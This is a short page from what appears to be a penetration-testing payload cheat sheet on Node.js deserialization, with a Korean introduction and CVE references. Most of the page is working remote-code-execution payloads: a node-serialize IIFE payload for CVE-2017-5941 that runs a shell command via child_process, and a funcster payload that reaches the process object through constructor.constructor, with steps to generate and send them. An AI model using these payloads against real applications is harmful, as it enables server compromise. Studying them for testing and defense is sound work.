# Node Deserialization

> Node.js deserialization은 JSON, BSON 등 구조화된 데이터를 나타내는 형식으로 직렬화한 값을 JavaScript 객체로 복원하는 과정입니다. Node.js 애플리케이션에서는 데이터 저장, 캐싱, 프로세스 간 통신에 serialization과 deserialization을 자주 사용합니다.

## Summary

* [Methodology](#methodology)
    * [node-serialize](#node-serialize)
    * [funcster](#funcster)
* [References](#references)

## Methodology

* In Node source code, look for:

    * `node-serialize`
    * `serialize-to-js`
    * `funcster`

### node-serialize

> An issue was discovered in the node-serialize package 0.0.4 for Node.js. Untrusted data passed into the `unserialize()` function can be exploited to achieve arbitrary code execution by passing a JavaScript Object with an Immediately Invoked Function Expression (IIFE).

1. Generate a serialized payload

    ```js
    var y = {
        rce : function(){
            require('child_process').exec('ls /', function(error,
            stdout, stderr) { console.log(stdout) });
        },
    }
    var serialize = require('node-serialize');
    console.log("Serialized: \n" + serialize.serialize(y));
    ```

2. Add bracket `()` to force the execution

    ```js
    {"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('ls /', function(error,stdout, stderr) { console.log(stdout) });}()"}
    ```

3. Send the payload

### funcster

```js
{"rce":{"__js_function":"function(){CMD=\"cmd /c calc\";const process = this.constructor.constructor('return this.process')();process.mainModule.require('child_process').exec(CMD,function(error,stdout,stderr){console.log(stdout)});}()"}}
```

## References

* [CVE-2017-5941 - National Vulnerability Database - February 9, 2017](https://web.archive.org/web/20190820172715/https://nvd.nist.gov/vuln/detail/CVE-2017-5941)
* [Exploiting Node.js deserialization bug for Remote Code Execution (CVE-2017-5941) - Ajin Abraham - October 31, 2018](https://web.archive.org/web/20181031111654/https://www.exploit-db.com/docs/english/41289-exploiting-node.js-deserialization-bug-for-remote-code-execution.pdf)
* [NodeJS Deserialization - gonczor - January 8, 2020](https://web.archive.org/web/20240530025137/https://blacksheephacks.pl/nodejs-deserialization/)
